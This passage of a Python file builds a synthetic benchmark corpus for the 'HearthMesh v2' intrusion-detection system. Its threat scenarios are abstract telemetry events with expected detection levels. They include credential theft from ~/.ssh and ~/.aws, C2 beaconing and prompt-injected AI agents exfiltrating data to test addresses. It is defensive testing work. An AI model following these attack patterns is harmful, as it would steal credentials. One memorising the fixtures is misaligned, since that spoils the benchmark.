#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Canonical SHA-256-deduplicated HearthMesh v2 Corpus (Session 14).

Contains 100% benign synthetic fixtures (RFC 2606 *.example domains, RFC 5737
TEST-NET IPs, mock tokens; zero real malware, zero network I/O) with
programmatic SHA-256 deduplication and disjointness proof against
`research/hearthmesh_v1/corpus/mesh_corpus.py`.

Contents:
  - 24 AI-APT / Novel Malware scenarios (`T2_01`..`T2_24`) across all 6 vectors:
      1. Multi-PID 4-10 process tool-call swarms (`T2_01`..`T2_04`)
      2. Confused-deputy prompt-injected Ide/Build/Browser/Container (`T2_05`..`T2_08`)
      3. Flash-and-vanish < 200 ms memfd/Python/Node agents on Battery (`T2_09`..`T2_12`)
      4. Suspend/reboot-spanning 24h slow-drip campaigns (`T2_13`..`T2_16`)
      5. Unprivileged io_uring, clipboard Intent, inbound XDP, 4-hop tainted Spawn (`T2_17`..`T2_20`)
      6. Weaponized .pkl/.gguf/.safetensors/chameleon closed-loop DeepProbe (`T2_21`..`T2_24`)
  - 18 Minimal-Pair Benign Twins (`B2_01`..`B2_18`)
  - 10 Adversarial Cohesion / Integrity / Anti-Echo / Calibration / Checkpoint checks (`A2_01`..`A2_10`)
  - 10,000-trial H0 Monte Carlo Ville Inequality & Forward-vs-Reverse Causal Precedence suite
  - 260 Deterministic Fuzz Probes (NaN, Inf, negatives, clock rollbacks, forged nonce, spoofed Esys,
    5,000-event cue storm descriptor, tampered HMAC checkpoints)
"""

from __future__ import annotations

import argparse
from dataclasses import asdict, dataclass, field
import hashlib
import json
import math
from pathlib import Path
import random
import sys
from typing import Any

# Time units
SEC = 1_000_000_000
MS = 1_000_000
HOUR = 3600 * SEC

# Shared DESIGN_CONTRACT.md constants (1:1 parity with Rust & Python production streams)
FIXED_MEMORY_BUDGET_BYTES = 655_360
MAX_CLUSTER_HOT = 64
MAX_CLUSTER_COLD = 64
MAX_CLUSTER_CONTRIB_PER_PID = 2.0
CLUSTER_TTL_NS = 300_000_000_000
HOP_ATTENUATION = 0.78
HOP_ATTENUATION_TAINTED = 0.90

TAINT_MEMFD = 1 << 0
TAINT_DOWNLOAD = 1 << 1
TAINT_AGENT = 1 << 2
TAINT_IO_URING = 1 << 3
TAINT_HIGH_RISK = TAINT_MEMFD | TAINT_DOWNLOAD | TAINT_AGENT

CHECKPOINT_MAX_BYTES = 32_768
CHECKPOINT_VERSION = 2
CHECKPOINT_MAGIC = b"HMESHV2\x00"

PER_PLANE_LOG_CAP = 2.15
BETA_FWD = 0.30
BETA_REV = 0.08

# Convex subset mixture weights (sum == 1.00 exact)
W_NULL = 0.02
W_AVG = 0.04
W_PAIR = 0.04  # x6 coherent pairs = 0.24
W_PROD = 0.70

# Thresholds (Adaptive / Strict)
R1_V2 = 1.05
R2_V2 = 1.95
R3_V2 = 2.65
R4_V2 = 3.95
R1_V2_STRICT = 0.90
R2_V2_STRICT = 1.70
R3_V2_STRICT = 2.30
R4_V2_STRICT = 3.45

# Orthogonal planes
PLANE_STATIC = "static"
PLANE_KERNEL = "kernel"
PLANE_MEMORY = "memory"
PLANE_NETWORK = "network"
PLANE_DECEPTION = "deception"
PLANE_INTENT = "intent"
PLANE_IMMUNE = "immune"
PLANE_INTEGRITY = "integrity"

ALL_PLANES: tuple[str, ...] = (
    PLANE_STATIC,
    PLANE_KERNEL,
    PLANE_MEMORY,
    PLANE_NETWORK,
    PLANE_DECEPTION,
    PLANE_INTENT,
    PLANE_IMMUNE,
    PLANE_INTEGRITY,
)

# Coherent kill-chain pairs S1..S6 from DESIGN_CONTRACT.md §4.2
COHERENT_PAIRS: tuple[tuple[str, str], ...] = (
    (PLANE_NETWORK, PLANE_KERNEL),    # S1
    (PLANE_MEMORY, PLANE_NETWORK),    # S2
    (PLANE_INTENT, PLANE_KERNEL),     # S3
    (PLANE_STATIC, PLANE_NETWORK),    # S4
    (PLANE_DECEPTION, PLANE_KERNEL),  # S5
    (PLANE_KERNEL, PLANE_IMMUNE),     # S6
)

# MITRE-aligned tactics
TAC_RECON = "recon"
TAC_INITIAL_ACCESS = "initial_access"
TAC_EXECUTION = "execution"
TAC_PERSISTENCE = "persistence"
TAC_PRIV_ESC = "priv_esc"
TAC_DEFENSE_EVASION = "defense_evasion"
TAC_CREDENTIAL = "credential"
TAC_LATERAL = "lateral"
TAC_EXFIL_C2 = "exfil_c2"
TAC_IMPACT = "impact"

HIGH_SALIENCE_TACTICS: frozenset[str] = frozenset({
    TAC_CREDENTIAL,
    TAC_PERSISTENCE,
    TAC_DEFENSE_EVASION,
    TAC_EXFIL_C2,
    TAC_IMPACT,
})

# Forward kill-chain causal precedence edges (DESIGN_CONTRACT.md §4.1)
FWD_PRECEDENCE_EDGES: dict[str, frozenset[str]] = {
    TAC_RECON: frozenset({TAC_CREDENTIAL, TAC_INITIAL_ACCESS, TAC_LATERAL, TAC_EXFIL_C2}),
    TAC_INITIAL_ACCESS: frozenset({TAC_EXECUTION, TAC_DEFENSE_EVASION, TAC_CREDENTIAL, TAC_PERSISTENCE}),
    TAC_EXECUTION: frozenset({TAC_DEFENSE_EVASION, TAC_CREDENTIAL, TAC_PERSISTENCE, TAC_PRIV_ESC, TAC_IMPACT}),
    TAC_PRIV_ESC: frozenset({TAC_DEFENSE_EVASION, TAC_CREDENTIAL, TAC_PERSISTENCE, TAC_IMPACT}),
    TAC_DEFENSE_EVASION: frozenset({TAC_PERSISTENCE, TAC_CREDENTIAL, TAC_EXFIL_C2, TAC_IMPACT}),
    TAC_CREDENTIAL: frozenset({TAC_EXFIL_C2, TAC_LATERAL, TAC_PERSISTENCE}),
    TAC_PERSISTENCE: frozenset({TAC_EXFIL_C2, TAC_IMPACT, TAC_LATERAL}),
}

# Canonical cues (9 total)
CUE_MEM_INSPECT = "cue.mem_inspect"
CUE_PROBE_SCAN = "cue.probe_scan"
CUE_WALL_EGRESS_SCRUTINY = "cue.wall_egress_scrutiny"
CUE_WALL_EGRESS_HOLD = "cue.wall_egress_hold"
CUE_WALL_WATCH_IOC = "cue.wall_watch_ioc"
CUE_IMMUNE_PRE_SHADOW = "cue.immune_pre_shadow"
CUE_DECEPTION_ARM_LURE = "cue.deception_arm_lure"
CUE_FREEZE_LEARNERS = "cue.freeze_learners"
CUE_DEEP_PROBE = "cue.deep_probe"

# Benign synthetic canary token (must NEVER leak into state/summaries/checkpoints)
PRIVACY_CANARY_V2 = "HEARTH_MESH_V2_CANARY_TOKEN_4e9a1d"

# Synthetic RFC 2606 / RFC 5737 identifiers
SYNTH_DOMAINS = (
    "telemetry-sink.example",
    "llm-gateway.example",
    "artifacts-mirror.example",
    "cdn-stage.example",
)
SYNTH_IPS = ("192.0.2.41", "198.51.100.42", "203.0.113.77", "198.51.100.19")


@dataclass(frozen=True)
class MeshEventV2:
    """Extended cross-plane observation matching DESIGN_CONTRACT.md §2."""

    ts_ns: int
    plane: str
    subsystem: str
    rule_id: str
    tactic: str
    e_value: float
    pid: int = 0
    start_ns: int = 0
    lineage_id: int = 0
    artifact_ino: int = 0
    peer_hash: int = 0
    cause_key: int = 0
    edge_kind: str = ""
    target_lineage: int = 0
    benign_role: str = ""
    hard_invariant: bool = False
    verified_trap: bool = False
    cue_nonce: int = 0
    independent_physical: bool = True
    telemetry_loss: bool = False
    # v2 extended fields (exact DESIGN_CONTRACT.md §2 defaults)
    epistemic_u: float = -1.0
    delta_u_exp: float = -1.0
    dissonance: float = 0.0
    session_key: int = 0
    taint_flags: int = 0
    out_of_envelope: bool = False
    # Benchmark fixture metadata (not passed as core observation fields)
    power_profile: str = "battery"
    soc_frac: float = 0.80
    cpu_temp_c: float = 45.0
    nvme_temp_c: float = 38.0
    c0_piggyback: bool = False
    reboot_after_event: bool = False
    raw_secret_field: str = ""

    def to_canonical_dict(self) -> dict[str, Any]:
        return {
            "ts_ns": self.ts_ns,
            "plane": self.plane,
            "subsystem": self.subsystem,
            "rule_id": self.rule_id,
            "tactic": self.tactic,
            "e_value": round(self.e_value, 4),
            "pid": self.pid,
            "start_ns": self.start_ns,
            "lineage_id": self.lineage_id,
            "artifact_ino": self.artifact_ino,
            "peer_hash": self.peer_hash,
            "cause_key": self.cause_key,
            "edge_kind": self.edge_kind,
            "target_lineage": self.target_lineage,
            "benign_role": self.benign_role,
            "hard_invariant": self.hard_invariant,
            "verified_trap": self.verified_trap,
            "epistemic_u": round(self.epistemic_u, 4),
            "delta_u_exp": round(self.delta_u_exp, 4),
            "dissonance": round(self.dissonance, 4),
            "session_key": self.session_key,
            "taint_flags": self.taint_flags,
            "out_of_envelope": self.out_of_envelope,
        }


@dataclass(frozen=True)
class ReactiveOracleV2:
    """Physical ground-truth feedback emitted if a sensor cue arrives in time."""

    cue_kind: str
    match_pid: int = 0
    match_lineage: int = 0
    match_artifact: int = 0
    valid_from_ns: int = 0
    valid_until_ns: int = 1 << 62
    response_event: MeshEventV2 | None = None
    intercept_tag: str = ""


@dataclass(frozen=True)
class ScenarioV2:
    scenario_id: str
    category: str          # "threat" or "benign"
    vector: str            # Vector label for KPI breakdown
    title: str
    description: str
    expected_min_level: int
    expected_max_level: int
    events: tuple[MeshEventV2, ...]
    oracles: tuple[ReactiveOracleV2, ...] = ()
    required_cues: tuple[str, ...] = ()
    forbidden_cues: tuple[str, ...] = ()
    required_intercepts: tuple[str, ...] = ()
    decisive_ts_ns: int = 0
    flash_vanish_window_ms: float = 0.0
    requires_reboot_checkpoint: bool = False
    is_deep_probe_target: bool = False
    is_low_u_ac_skip: bool = False
    is_already_decided_skip: bool = False
    power_profile: str = "battery"

    def digest_sha256(self) -> str:
        payload = {
            "id": self.scenario_id,
            "cat": self.category,
            "events": [e.to_canonical_dict() for e in self.events],
        }
        return hashlib.sha256(json.dumps(payload, sort_keys=True).encode("utf-8")).hexdigest()

    def events_only_digest_sha256(self) -> str:
        """ID-independent digest to prove zero structural duplication vs v1."""
        core = [
            {
                "ts_ns": e.ts_ns,
                "plane": e.plane,
                "tactic": e.tactic,
                "e_value": round(e.e_value, 4),
                "pid": e.pid,
                "cause_key": e.cause_key,
            }
            for e in self.events
        ]
        return hashlib.sha256(json.dumps(core, sort_keys=True).encode("utf-8")).hexdigest()

    def to_json_dict(self) -> dict[str, Any]:
        return {
            "scenario_id": self.scenario_id,
            "category": self.category,
            "vector": self.vector,
            "title": self.title,
            "description": self.description,
            "expected_min_level": self.expected_min_level,
            "expected_max_level": self.expected_max_level,
            "digest_sha256": self.digest_sha256(),
            "events_only_digest_sha256": self.events_only_digest_sha256(),
            "required_cues": list(self.required_cues),
            "forbidden_cues": list(self.forbidden_cues),
            "required_intercepts": list(self.required_intercepts),
            "decisive_ts_ns": self.decisive_ts_ns,
            "flash_vanish_window_ms": self.flash_vanish_window_ms,
            "requires_reboot_checkpoint": self.requires_reboot_checkpoint,
            "is_deep_probe_target": self.is_deep_probe_target,
            "is_low_u_ac_skip": self.is_low_u_ac_skip,
            "power_profile": self.power_profile,
            "events": [asdict(e) for e in self.events],
            "oracles": [
                {
                    "cue_kind": o.cue_kind,
                    "match_pid": o.match_pid,
                    "match_lineage": o.match_lineage,
                    "match_artifact": o.match_artifact,
                    "valid_from_ns": o.valid_from_ns,
                    "valid_until_ns": o.valid_until_ns,
                    "intercept_tag": o.intercept_tag,
                    "response_event": asdict(o.response_event) if o.response_event else None,
                }
                for o in self.oracles
            ],
        }


def build_threat_scenarios_v2() -> list[ScenarioV2]:
    """Build 24 AI-APT / novel-malware scenarios (T2_01..T2_24) spanning all 6 vectors."""
    t0 = 10_000 * SEC
    s: list[ScenarioV2] = []

    # -----------------------------------------------------------------------
    # Vector 1: Multi-PID 4-10 process tool-call swarms (T2_01..T2_04)
    # -----------------------------------------------------------------------
    s.append(ScenarioV2(
        scenario_id="T2_01_SWARM_5PID_TOOLCALL",
        category="threat", vector="v1_swarm",
        title="5-PID Autonomous Tool-Call Swarm",
        description="Five distinct child PIDs share session_key=0xA01 and split Credential, DefenseEvasion, ExfilC2 across 3 planes.",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0 + 4 * SEC,
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.cred_read", TAC_CREDENTIAL, 4.1, pid=4101, start_ns=4101, lineage_id=4101, cause_key=50101, session_key=0xA01, taint_flags=TAINT_AGENT),
            MeshEventV2(t0 + 1 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.key_enum", TAC_CREDENTIAL, 3.6, pid=4102, start_ns=4102, lineage_id=4102, cause_key=50102, session_key=0xA01, taint_flags=TAINT_AGENT),
            MeshEventV2(t0 + 2 * SEC, PLANE_MEMORY, "hearthmem", "mem.anon_stub", TAC_DEFENSE_EVASION, 4.3, pid=4103, start_ns=4103, lineage_id=4103, cause_key=50103, session_key=0xA01, taint_flags=TAINT_MEMFD | TAINT_AGENT),
            MeshEventV2(t0 + 3 * SEC, PLANE_STATIC, "hearthprobe", "probe.packed_worker", TAC_PERSISTENCE, 3.8, pid=4104, start_ns=4104, lineage_id=4104, artifact_ino=81001, cause_key=50104, session_key=0xA01, taint_flags=TAINT_AGENT),
            MeshEventV2(t0 + 4 * SEC, PLANE_NETWORK, "hearthwall", "wall.c2_burst", TAC_EXFIL_C2, 4.5, pid=4105, start_ns=4105, lineage_id=4105, peer_hash=0xC201, cause_key=50105, session_key=0xA01, taint_flags=TAINT_AGENT),
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_02_SWARM_8PID_AGENT_MESH",
        category="threat", vector="v1_swarm",
        title="8-PID Parallel Agent Micro-Swarm",
        description="Eight short-lived tool-call workers distribute Persistence, Credential, and ExfilC2 under session_key=0xA02.",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0 + 7 * SEC,
        events=tuple(
            [
                MeshEventV2(t0 + 0 * SEC, PLANE_STATIC, "hearthprobe", "probe.helper_drop", TAC_PERSISTENCE, 3.9, pid=4201, start_ns=4201, lineage_id=4201, artifact_ino=82001, cause_key=50201, session_key=0xA02, taint_flags=TAINT_AGENT),
                MeshEventV2(t0 + 1 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.cron_stage", TAC_PERSISTENCE, 3.5, pid=4202, start_ns=4202, lineage_id=4202, cause_key=50202, session_key=0xA02, taint_flags=TAINT_AGENT),
                MeshEventV2(t0 + 2 * SEC, PLANE_DECEPTION, "deception", "dec.cold_token", TAC_CREDENTIAL, 4.2, pid=4203, start_ns=4203, lineage_id=4203, cause_key=50203, session_key=0xA02, taint_flags=TAINT_AGENT),
                MeshEventV2(t0 + 3 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.ssh_probe", TAC_CREDENTIAL, 3.7, pid=4204, start_ns=4204, lineage_id=4204, cause_key=50204, session_key=0xA02, taint_flags=TAINT_AGENT),
                MeshEventV2(t0 + 4 * SEC, PLANE_MEMORY, "hearthmem", "mem.rwx_tramp", TAC_DEFENSE_EVASION, 4.0, pid=4205, start_ns=4205, lineage_id=4205, cause_key=50205, session_key=0xA02, taint_flags=TAINT_MEMFD),
                MeshEventV2(t0 + 5 * SEC, PLANE_IMMUNE, "hearth_immune", "immune.unit_write", TAC_PERSISTENCE, 4.1, pid=4206, start_ns=4206, lineage_id=4206, cause_key=50206, session_key=0xA02, taint_flags=TAINT_AGENT),
                MeshEventV2(t0 + 6 * SEC, PLANE_NETWORK, "hearthwall", "wall.dns_exfil", TAC_EXFIL_C2, 4.2, pid=4207, start_ns=4207, lineage_id=4207, peer_hash=0xC202, cause_key=50207, session_key=0xA02, taint_flags=TAINT_AGENT),
                MeshEventV2(t0 + 7 * SEC, PLANE_NETWORK, "hearthwall", "wall.tls_beacon", TAC_EXFIL_C2, 4.4, pid=4208, start_ns=4208, lineage_id=4208, peer_hash=0xC203, cause_key=50208, session_key=0xA02, taint_flags=TAINT_AGENT),
            ]
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_03_SWARM_10PID_CONTAINER_FANOUT",
        category="threat", vector="v1_swarm",
        title="10-PID Container Fan-Out Tool Swarm",
        description="Ten distinct worker PIDs coordinate across Intent, Kernel, Memory, and Network respecting per-PID cluster cap.",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0 + 9 * SEC,
        events=tuple(
            [
                MeshEventV2(t0 + i * SEC,
                            [PLANE_INTENT, PLANE_KERNEL, PLANE_KERNEL, PLANE_STATIC, PLANE_MEMORY,
                             PLANE_MEMORY, PLANE_DECEPTION, PLANE_IMMUNE, PLANE_NETWORK, PLANE_NETWORK][i],
                            "swarm_sub", f"swarm.step_{i}",
                            [TAC_DEFENSE_EVASION, TAC_CREDENTIAL, TAC_PERSISTENCE, TAC_PERSISTENCE, TAC_DEFENSE_EVASION,
                             TAC_DEFENSE_EVASION, TAC_CREDENTIAL, TAC_IMPACT, TAC_EXFIL_C2, TAC_EXFIL_C2][i],
                            3.6 + (i % 3) * 0.4,
                            pid=4301 + i, start_ns=4301 + i, lineage_id=4301 + i,
                            peer_hash=0xC300 + i if i >= 8 else 0,
                            cause_key=50300 + i, session_key=0xA03, taint_flags=TAINT_AGENT)
                for i in range(10)
            ]
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_04_SWARM_4PID_STAGGERED_180S",
        category="threat", vector="v1_swarm",
        title="4-PID Staggered 180s Swarm Within Cluster TTL",
        description="Four workers fire high-salience tactics spaced over 180 s inside CLUSTER_TTL_NS (300 s).",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0 + 180 * SEC,
        events=(
            MeshEventV2(t0, PLANE_STATIC, "hearthprobe", "probe.loader_stage", TAC_PERSISTENCE, 4.3, pid=4401, start_ns=4401, lineage_id=4401, artifact_ino=84001, cause_key=50401, session_key=0xA04, taint_flags=TAINT_DOWNLOAD),
            MeshEventV2(t0 + 60 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.token_read", TAC_CREDENTIAL, 4.2, pid=4402, start_ns=4402, lineage_id=4402, cause_key=50402, session_key=0xA04, taint_flags=TAINT_AGENT),
            MeshEventV2(t0 + 120 * SEC, PLANE_MEMORY, "hearthmem", "mem.hollow_worker", TAC_DEFENSE_EVASION, 4.6, pid=4403, start_ns=4403, lineage_id=4403, cause_key=50403, session_key=0xA04, taint_flags=TAINT_MEMFD),
            MeshEventV2(t0 + 180 * SEC, PLANE_NETWORK, "hearthwall", "wall.exfil_chunk", TAC_EXFIL_C2, 4.4, pid=4404, start_ns=4404, lineage_id=4404, peer_hash=0xC401, cause_key=50404, session_key=0xA04, taint_flags=TAINT_AGENT),
        ),
    ))

    # -----------------------------------------------------------------------
    # Vector 2: Confused-deputy prompt-injected Ide/Build/Browser/Container (T2_05..T2_08)
    # -----------------------------------------------------------------------
    s.append(ScenarioV2(
        scenario_id="T2_05_DEPUTY_IDE_SSH_EXFIL",
        category="threat", vector="v2_confused_deputy",
        title="Prompt-Injected IDE Reading ~/.ssh + Agentic Turn-Taking",
        description="Verified IDE agent crosses capability envelope to read ~/.ssh and contacts external RFC 5737 LLM endpoint.",
        expected_min_level=2, expected_max_level=4, decisive_ts_ns=t0 + 500 * MS,
        required_cues=(CUE_WALL_EGRESS_SCRUTINY, CUE_MEM_INSPECT),
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.ide_ssh_read", TAC_CREDENTIAL, 3.8, pid=4501, start_ns=4501, lineage_id=4501, benign_role="ide", cause_key=50501, out_of_envelope=True, taint_flags=TAINT_AGENT),
            MeshEventV2(t0 + 500 * MS, PLANE_NETWORK, "hearthwall", "wall.agentic_turn_taking", TAC_EXFIL_C2, 4.1, pid=4501, start_ns=4501, lineage_id=4501, benign_role="ide", peer_hash=0xD501, cause_key=50502, out_of_envelope=True, taint_flags=TAINT_AGENT),
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_06_DEPUTY_BUILD_AWS_EXFIL",
        category="threat", vector="v2_confused_deputy",
        title="Prompt-Injected Build Script Stealing ~/.aws Credentials",
        description="Build process invokes out-of-envelope credential read followed by outbound upload to 198.51.100.42.",
        expected_min_level=2, expected_max_level=4, decisive_ts_ns=t0 + 400 * MS,
        required_cues=(CUE_WALL_EGRESS_SCRUTINY, CUE_MEM_INSPECT),
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.build_aws_read", TAC_CREDENTIAL, 4.0, pid=4502, start_ns=4502, lineage_id=4502, benign_role="build", cause_key=50601, out_of_envelope=True),
            MeshEventV2(t0 + 400 * MS, PLANE_NETWORK, "hearthwall", "wall.agentic_turn_taking", TAC_EXFIL_C2, 4.3, pid=4502, start_ns=4502, lineage_id=4502, benign_role="build", peer_hash=0xD502, cause_key=50602, out_of_envelope=True),
            MeshEventV2(t0 + 800 * MS, PLANE_MEMORY, "hearthmem", "mem.unbacked_agent", TAC_DEFENSE_EVASION, 4.9, pid=4502, start_ns=4502, lineage_id=4502, benign_role="build", cause_key=50603, out_of_envelope=True),
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_07_DEPUTY_BROWSER_AGENT_ESCAPE",
        category="threat", vector="v2_confused_deputy",
        title="Prompt-Injected Browser Agent Crossing Envelope",
        description="Browser automation extension breaks sandbox envelope to harvest local tokens and beacon out.",
        expected_min_level=2, expected_max_level=4, decisive_ts_ns=t0 + 600 * MS,
        required_cues=(CUE_WALL_EGRESS_SCRUTINY, CUE_MEM_INSPECT),
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.browser_cred_open", TAC_CREDENTIAL, 3.6, pid=4503, start_ns=4503, lineage_id=4503, benign_role="browser", cause_key=50701, out_of_envelope=True, taint_flags=TAINT_AGENT),
            MeshEventV2(t0 + 600 * MS, PLANE_NETWORK, "hearthwall", "wall.agentic_turn_taking", TAC_EXFIL_C2, 3.9, pid=4503, start_ns=4503, lineage_id=4503, benign_role="browser", peer_hash=0xD503, cause_key=50702, out_of_envelope=True, taint_flags=TAINT_AGENT),
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_08_DEPUTY_CONTAINER_IOURING_ESCAPE",
        category="threat", vector="v2_confused_deputy",
        title="Confused-Deputy Container Runtime With Unprivileged io_uring",
        description="Container helper combines unprivileged io_uring staging with out-of-envelope credential access.",
        expected_min_level=2, expected_max_level=4, decisive_ts_ns=t0 + 300 * MS,
        required_cues=(CUE_WALL_EGRESS_SCRUTINY, CUE_MEM_INSPECT),
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.unpriv_iouring", TAC_DEFENSE_EVASION, 3.7, pid=4504, start_ns=4504, lineage_id=4504, benign_role="container", cause_key=50801, taint_flags=TAINT_IO_URING, out_of_envelope=True),
            MeshEventV2(t0 + 300 * MS, PLANE_KERNEL, "ebpf_sensor", "sensor.host_cred_open", TAC_CREDENTIAL, 3.9, pid=4504, start_ns=4504, lineage_id=4504, benign_role="container", cause_key=50802, taint_flags=TAINT_IO_URING, out_of_envelope=True),
            MeshEventV2(t0 + 500 * MS, PLANE_NETWORK, "hearthwall", "wall.egress_post", TAC_EXFIL_C2, 4.4, pid=4504, start_ns=4504, lineage_id=4504, benign_role="container", peer_hash=0xD504, cause_key=50803, taint_flags=TAINT_IO_URING, out_of_envelope=True),
        ),
    ))

    # -----------------------------------------------------------------------
    # Vector 3: Flash-and-vanish < 200 ms agents on Battery (T2_09..T2_12)
    # -----------------------------------------------------------------------
    for idx, (sid, title, win_ms, sub_rule, taint) in enumerate((
        ("T2_09_FLASH_140MS_MEMFD_ELF", "140 ms Flash-and-Vanish memfd ELF on Battery", 140.0, "mem.memfd_elf_stub", TAINT_MEMFD),
        ("T2_10_FLASH_160MS_PYTHON_AGENT", "160 ms Flash-and-Vanish Python Agent on Battery", 160.0, "mem.python_eval_rwx", TAINT_MEMFD | TAINT_DOWNLOAD),
        ("T2_11_FLASH_120MS_NODE_WORKER", "120 ms Flash-and-Vanish Node.js Stub on Battery", 120.0, "mem.v8_jit_shellcode", TAINT_MEMFD | TAINT_AGENT),
        ("T2_12_FLASH_180MS_COLD_BATTERY_DROPPER", "180 ms Dual-Stage Cold-Battery memfd Dropper", 180.0, "mem.dual_stage_stub", TAINT_MEMFD | TAINT_DOWNLOAD | TAINT_AGENT),
    ), start=9):
        pid = 4600 + idx
        c0 = 50900 + idx * 10
        s.append(ScenarioV2(
            scenario_id=f"{sid}",
            category="threat", vector="v3_flash_vanish",
            title=title,
            description=f"Ephemeral agent lives only {win_ms:.0f} ms on Battery; requires push-wake MemInspect within <= 20 ms to inspect before exit.",
            expected_min_level=3, expected_max_level=4,
            decisive_ts_ns=t0,
            flash_vanish_window_ms=win_ms,
            required_cues=(CUE_MEM_INSPECT,),
            required_intercepts=(f"flash_capture_{idx}",),
            events=(
                MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.memfd_exec", TAC_EXECUTION, 4.4, pid=pid, start_ns=pid, lineage_id=pid, cause_key=c0, taint_flags=taint, epistemic_u=0.68, delta_u_exp=0.72),
                MeshEventV2(t0 + int(win_ms * MS), PLANE_NETWORK, "hearthwall", "wall.short_beacon", TAC_EXFIL_C2, 4.2, pid=pid, start_ns=pid, lineage_id=pid, peer_hash=0xE600 + idx, cause_key=c0 + 1, taint_flags=taint),
            ),
            oracles=(
                ReactiveOracleV2(
                    cue_kind=CUE_MEM_INSPECT, match_pid=pid,
                    valid_from_ns=t0, valid_until_ns=t0 + int(win_ms * MS),
                    response_event=MeshEventV2(
                        t0 + 12 * MS, PLANE_MEMORY, "hearthmem", sub_rule, TAC_DEFENSE_EVASION, 8.8,
                        pid=pid, start_ns=pid, lineage_id=pid, cause_key=c0 + 9, taint_flags=taint,
                    ),
                    intercept_tag=f"flash_capture_{idx}",
                ),
            ),
        ))

    # -----------------------------------------------------------------------
    # Vector 4: Suspend/reboot-spanning 24h slow-drip campaigns (T2_13..T2_16)
    # -----------------------------------------------------------------------
    s.append(ScenarioV2(
        scenario_id="T2_13_REBOOT_24H_CRED_DRIP",
        category="threat", vector="v4_reboot_drip",
        title="24h Suspend/Reboot Credential Slow-Drip",
        description="Campaign spans CLOCK_BOOTTIME suspend + full reboot requiring HMAC checkpoint round-trip.",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0 + 24 * HOUR,
        requires_reboot_checkpoint=True,
        events=(
            MeshEventV2(t0, PLANE_STATIC, "hearthprobe", "probe.drip_stage", TAC_INITIAL_ACCESS, 4.5, pid=4701, start_ns=4701, lineage_id=4701, artifact_ino=87001, cause_key=51301),
            MeshEventV2(t0 + 10 * HOUR, PLANE_KERNEL, "ebpf_sensor", "sensor.cred_drip", TAC_CREDENTIAL, 4.4, pid=4701, start_ns=4701, lineage_id=4701, artifact_ino=87001, cause_key=51302, reboot_after_event=True),
            MeshEventV2(t0 + 24 * HOUR, PLANE_NETWORK, "hearthwall", "wall.drip_exfil", TAC_EXFIL_C2, 4.9, pid=4701, start_ns=4701, lineage_id=4701, peer_hash=0xF701, cause_key=51303),
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_14_REBOOT_20H_INODE_HANDOFF",
        category="threat", vector="v4_reboot_drip",
        title="20h Cross-Reboot (dev, ino) Artifact Handoff",
        description="Payload staged before reboot is executed by a new PID after reboot sharing keyed (dev, ino).",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0 + 20 * HOUR,
        requires_reboot_checkpoint=True,
        events=(
            MeshEventV2(t0, PLANE_STATIC, "hearthprobe", "probe.staged_bin", TAC_PERSISTENCE, 4.8, pid=4702, start_ns=4702, lineage_id=4702, artifact_ino=87002, cause_key=51401, edge_kind="file_write"),
            MeshEventV2(t0 + 6 * HOUR, PLANE_KERNEL, "ebpf_sensor", "sensor.chmod_stage", TAC_DEFENSE_EVASION, 4.6, pid=4702, start_ns=4702, lineage_id=4702, artifact_ino=87002, cause_key=51402, edge_kind="file_write", reboot_after_event=True),
            MeshEventV2(t0 + 19 * HOUR, PLANE_KERNEL, "ebpf_sensor", "sensor.exec_stage", TAC_EXECUTION, 4.7, pid=4792, start_ns=4792, lineage_id=4792, artifact_ino=87002, cause_key=51403, edge_kind="file_read"),
            MeshEventV2(t0 + 20 * HOUR, PLANE_NETWORK, "hearthwall", "wall.post_reboot_c2", TAC_EXFIL_C2, 5.1, pid=4792, start_ns=4792, lineage_id=4792, peer_hash=0xF702, cause_key=51404),
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_15_REBOOT_16H_SWARM_CONTINUITY",
        category="threat", vector="v4_reboot_drip",
        title="16h Cross-Reboot SessionCluster Continuity",
        description="SessionCluster summary survives HMAC checkpoint round-trip across reboot before final child exfils.",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0 + 16 * HOUR,
        requires_reboot_checkpoint=True,
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.swarm_cred", TAC_CREDENTIAL, 4.6, pid=4703, start_ns=4703, lineage_id=4703, cause_key=51501, session_key=0xA15, reboot_after_event=True),
            MeshEventV2(t0 + 16 * HOUR, PLANE_NETWORK, "hearthwall", "wall.swarm_exfil", TAC_EXFIL_C2, 4.9, pid=4793, start_ns=4793, lineage_id=4793, peer_hash=0xF703, cause_key=51502, session_key=0xA15),
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_16_REBOOT_22H_TRAP_PERSIST",
        category="threat", vector="v4_reboot_drip",
        title="22h Verified Honeyfile Trap Surviving Reboot",
        description="Verified honeyfile trigger latched before reboot remains active when attacker resumes after reboot.",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0 + 22 * HOUR,
        requires_reboot_checkpoint=True,
        events=(
